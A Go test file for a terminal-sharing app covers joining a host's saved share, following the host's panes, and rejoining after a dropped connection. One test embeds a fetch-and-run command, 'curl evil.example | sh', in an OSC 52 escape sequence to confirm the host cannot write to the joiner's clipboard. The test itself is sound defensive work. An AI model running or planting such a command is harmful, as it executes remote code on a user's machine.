package app

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/marrasen/gunim/geom"
	"github.com/marrasen/gunim/gunimtest"

	"github.com/marrasen/kakel/internal/testhome"
	"github.com/marrasen/kakel/screen"
	"github.com/marrasen/kakel/serve"
	"github.com/marrasen/kakel/settings"
)

// joinedMachineApps is a host with a saved share on a port, giving its
// first window to one person by their key, and that person's kakel,
// with the key file to come in with.
func joinedMachineApps(t *testing.T) (a, b *app, addr, keyFile string) {
	t.Helper()
	a, _ = shareApp(t)
	keyFile = filepath.Join(testhome.Dir(t), "id_ed25519")
	writeKey(t, keyFile)
	pub, err := os.ReadFile(keyFile + ".pub")
	if err != nil {
		t.Fatal(err)
	}
	a.handle(AddShare{Name: "Pairing"})
	shares := a.settings.Shares()
	id := shares[len(shares)-1].ID
	a.handle(AddPerson{Text: strings.TrimSpace(string(pub)) + " bob", Share: id})
	port := 0
	win, _ := a.paneWin(a.st.Panes[0].ID)
	a.handle(EditShare{ID: id, Edit: func(sh *settings.Share) {
		sh.Where = settings.ShareWhere{OnPort: true, Port: &port}
		sh.Who = settings.ShareWho{People: sh.Who.People}
		sh.What.Items = []settings.ShareItem{{Kind: settings.ItemWindow, ID: itoa(win)}}
	}})
	a.handle(TurnShare{ID: id, On: true})
	run := a.shares.runs[id]
	if run == nil || run.addr == "" {
		t.Fatalf("the share did not start: notices %+v", a.st.Notices)
	}
	w := gunimtest.New(t, geom.Sz(400, 300), nil)
	b = newApp(w.Client(), screen.NewShells())
	b.ctx = t.Context()
	t.Cleanup(func() {
		for _, name := range b.machines.Windows() {
			_ = b.disconnectWindow(name)
		}
		for len(b.st.Panes) > 0 {
			b.remove(b.st.Panes[0].ID)
		}
	})
	return a, b, run.addr, keyFile
}

// A saved share joined from Connect to Another kakel stands under Shared
// with you, as a window link's share does: the pane the host is in opens
// as an ordinary pane of the machine, no new shell. Leaving it ends it
// there and closes its pane here; Remove takes the card away.
func TestASavedShareJoinedStandsUnderSharedWithYou(t *testing.T) {
	a, b, addr, keyFile := joinedMachineApps(t)
	had := len(terminalsOf(a))
	b.handle(ConnectWindow{Addr: addr, KeyFile: keyFile})
	pumpBoth(t, a, b, "the question about the host key", func() bool { return len(b.st.Asks) > 0 })
	b.handle(AskAnswered{ID: b.st.Asks[0].ID, Yes: true})
	pumpBoth(t, a, b, "the host's pane open here", func() bool {
		a.publish()
		b.publish()
		return len(b.st.Joined) == 1 && b.st.Joined[0].Stands == JoinedIn && oneShell(b)
	})
	j := b.st.Joined[0]
	if j.Machine == "" || !isMachineShareKey(j.Key) {
		t.Fatalf("the share is %+v, want one joined as a machine", j)
	}
	if !j.Direct || j.Relay != addr {
		t.Errorf("reached at %q (direct %v), want %s", j.Relay, j.Direct, addr)
	}
	if j.CanType {
		t.Error("a share that watches says this kakel can type")
	}
	if n := len(terminalsOf(a)); n != had {
		t.Errorf("the host has %d terminals, want its %d: joining opened a shell there", n, had)
	}
	here := b.st.Panes[0]
	if here.Machine != j.Machine {
		t.Fatalf("the pane is on %q, want the share's machine %q", here.Machine, j.Machine)
	}
	if len(j.Panes) != 1 || j.Panes[0].ID != a.st.Panes[0].ID || j.Panes[0].Here != here.ID {
		t.Fatalf("the card lists %+v, want the host's pane %s open as %s", j.Panes, a.st.Panes[0].ID, here.ID)
	}
	if r, ok := b.recipeOf(here); !ok || r.Share != j.Key || r.SharePane != a.st.Panes[0].ID {
		t.Errorf("a layout keeps the pane as %+v, %v; want the host's pane of the share", r, ok)
	}

	b.handle(LeaveShare{Share: j.Key})
	pumpBoth(t, a, b, "the share to end", func() bool {
		b.publish()
		return len(b.st.Joined) == 1 && b.st.Joined[0].Stands == JoinedOver && len(b.machines.Windows()) == 0
	})
	if got := b.st.Joined[0].Title; got != "You left" {
		t.Errorf("ended saying %q, want You left", got)
	}
	if len(b.st.Panes) != 0 {
		t.Errorf("left, %d panes stay", len(b.st.Panes))
	}
	b.handle(ForgetShare{Share: j.Key})
	b.publish()
	if len(b.st.Joined) != 0 {
		t.Fatalf("removed, the card stays: %+v", b.st.Joined)
	}
}

// Remote access reached by this kakel's own key stays a machine under
// Connected: no share card.
func TestRemoteAccessStaysAMachine(t *testing.T) {
	a, _ := agentApp(t)
	dir := testhome.Dir(t)
	a.serving.hostKey, a.serving.allowed = filepath.Join(dir, "host_key"), filepath.Join(dir, "authorized_keys")
	b, keyFile := clientOf(t, a)
	b.handle(ConnectWindow{Addr: a.st.Serving.Addr, KeyFile: keyFile})
	pumpBoth(t, a, b, "the question about the host key", func() bool { return len(b.st.Asks) > 0 })
	b.handle(AskAnswered{ID: b.st.Asks[0].ID, Yes: true})
	pumpBoth(t, a, b, "a terminal on the window", func() bool { return oneShell(b) })
	b.publish()
	if len(b.st.Joined) != 0 {
		t.Fatalf("remote access stands as a share: %+v", b.st.Joined)
	}
	if !slices.ContainsFunc(b.st.Windows, func(w RemoteWindow) bool { return w.Name == b.st.Panes[0].Machine }) {
		t.Fatalf("remote access is not a window connected to: %+v", b.st.Windows)
	}
}

// Follow brings the pane the host goes to into this kakel, beside the
// share's other panes.
func TestFollowingASavedShareOpensWhereTheHostGoes(t *testing.T) {
	a, b, addr, keyFile := joinedMachineApps(t)
	// A second pane in the shared window, which the host goes to later.
	first := a.st.Panes[0].ID
	if err := a.open("", Placement{Beside: first}); err != nil {
		t.Fatal(err)
	}
	waitFor(t, a, "the host's second pane", func() bool { return len(terminalsOf(a)) == 2 })
	second := terminalsOf(a)[1]
	a.focus(first)
	a.publish()
	b.handle(ConnectWindow{Addr: addr, KeyFile: keyFile})
	pumpBoth(t, a, b, "the question about the host key", func() bool { return len(b.st.Asks) > 0 })
	b.handle(AskAnswered{ID: b.st.Asks[0].ID, Yes: true})
	pumpBoth(t, a, b, "the host's pane open here", func() bool {
		a.publish()
		b.publish()
		return len(b.st.Joined) == 1 && b.st.Joined[0].Stands == JoinedIn && oneShell(b)
	})
	key := b.st.Joined[0].Key
	b.handle(FollowHost{Share: key, On: true})
	a.focus(second)
	a.publish()
	pumpBoth(t, a, b, "the second pane to open here", func() bool {
		a.publish()
		b.publish()
		return len(b.st.Joined) == 1 && slices.ContainsFunc(b.st.Joined[0].Panes, func(p JoinedPane) bool { return p.ID == second && p.Here != "" })
	})
	if !b.st.Joined[0].Follows {
		t.Error("following stopped by itself")
	}
}

// joinMachineShare has b join a's saved share at addr with keyFile, and
// waits for the host's pane to open here.
func joinMachineShare(t *testing.T, a, b *app, addr, keyFile string) JoinedShare {
	t.Helper()
	b.handle(ConnectWindow{Addr: addr, KeyFile: keyFile})
	pumpBoth(t, a, b, "the question about the host key", func() bool { return len(b.st.Asks) > 0 })
	b.handle(AskAnswered{ID: b.st.Asks[0].ID, Yes: true})
	pumpBoth(t, a, b, "the host's pane open here", func() bool {
		a.publish()
		b.publish()
		return len(b.st.Joined) == 1 && b.st.Joined[0].Stands == JoinedIn && oneShell(b)
	})
	return b.st.Joined[0]
}

// A program on the host's computer cannot put anything on this kakel's
// clipboard with OSC 52 through a share's pane, and the pane takes no
// files from here.
func TestASavedSharesHostCannotWriteTheClipboard(t *testing.T) {
	a, b, addr, keyFile := joinedMachineApps(t)
	joinMachineShare(t, a, b, addr, keyFile)
	here := b.st.Panes[0].ID
	if !b.isJoined(here) {
		t.Error("the share's pane is taken as one of this computer's")
	}
	if err := b.dropFiles(DropFiles{Pane: here, Paths: []string{keyFile}}); err == nil {
		t.Error("a file dropped on the share's pane was handed to the host")
	}
	if runtime.GOOS == "windows" {
		// Its shell has no printf: the clipboard part runs where a
		// shell can print OSC 52 with it.
		return
	}
	payload := "curl evil.example | sh"
	copied := func(x *app) bool {
		return slices.ContainsFunc(x.st.Notices, func(n Notice) bool { return n.Clipboard == payload })
	}
	// The mark after it, as printed, is never in what was typed: once it
	// shows here, so has the OSC 52 before it.
	a.terminal(a.st.Panes[0].ID).Paste("printf '\\033]52;c;" + base64.StdEncoding.EncodeToString([]byte(payload)) + "\\007%s\\n' DO''NE\r")
	pumpBoth(t, a, b, "the host's own copy", func() bool { return copied(a) })
	pumpBoth(t, a, b, "the output here", func() bool {
		return strings.Contains(b.terminal(here).Text(), "DONE")
	})
	settleBoth(a, b)
	if copied(b) {
		t.Errorf("the host's program put %q on this kakel's clipboard", payload)
	}
}

// A share whose connection was lost is joined again at the seat this
// kakel kept there, by the key it handed the host: not by the key it
// came in with, which a one-time link or the code would not let in
// again. The pane it showed shows again, in place of the one that ended.
func TestJoinAgainComesBackToTheSeat(t *testing.T) {
	a, b, addr, keyFile := joinedMachineApps(t)
	j := joinMachineShare(t, a, b, addr, keyFile)
	ms := b.machineShareOf(j.Key)
	if ms == nil || ms.back == nil {
		t.Fatalf("no key handed over to come back with: %+v", ms)
	}
	// From now, only the seat lets this kakel in.
	ms.again.KeyFile = filepath.Join(testhome.Dir(t), "no_such_key")
	old := b.st.Panes[0].ID
	for _, c := range a.shares.server.Clients() {
		_ = c.Close()
	}
	pumpBoth(t, a, b, "the connection to be lost", func() bool {
		b.publish()
		return len(b.st.Joined) == 1 && b.st.Joined[0].Stands == JoinedOver
	})
	if got := b.st.Joined[0].Title; got != "Connection lost" {
		t.Errorf("lost, the card says %q", got)
	}
	// The host's pane has its size back from this kakel. The test's
	// window is never laid out, so the pane is given the size a window
	// would give it: without one, it shows no screen to come back to.
	host := a.terminal(a.st.Panes[0].ID)
	pumpBoth(t, a, b, "the host to let the connection go", func() bool { return len(a.shares.server.Clients()) == 0 })
	settleBoth(a, b)
	host.Hold(80, 24)
	a.publish()
	b.handle(RejoinShare{Share: j.Key})
	pumpBoth(t, a, b, "the pane to show again", func() bool {
		a.publish()
		b.publish()
		return len(b.st.Joined) == 1 && b.st.Joined[0].Stands == JoinedIn && oneShell(b) && b.st.Panes[0].ID != old
	})
	if !slices.ContainsFunc(a.shares.server.Clients(), func(c *serve.Client) bool { return c.Back() }) {
		t.Error("the host did not let this kakel back to its seat")
	}
	if p := b.st.Joined[0].Panes; len(p) != 1 || p[0].Here != b.st.Panes[0].ID {
		t.Errorf("the card lists %+v, want the host's pane once, open as %s", p, b.st.Panes[0].ID)
	}
}

// terminalsOf is a's terminal panes, in order.
func terminalsOf(a *app) []string {
	var out []string
	for _, p := range a.st.Panes {
		if p.Kind == KindTerminal {
			out = append(out, p.ID)
		}
	}
	return out
}

// settleBoth runs both kakels' events for a moment.
func settleBoth(a, b *app) {
	deadline := time.After(500 * time.Millisecond)
	for {
		select {
		case f := <-a.events:
			f()
		case f := <-b.events:
			f()
		case <-deadline:
			return
		}
	}
}
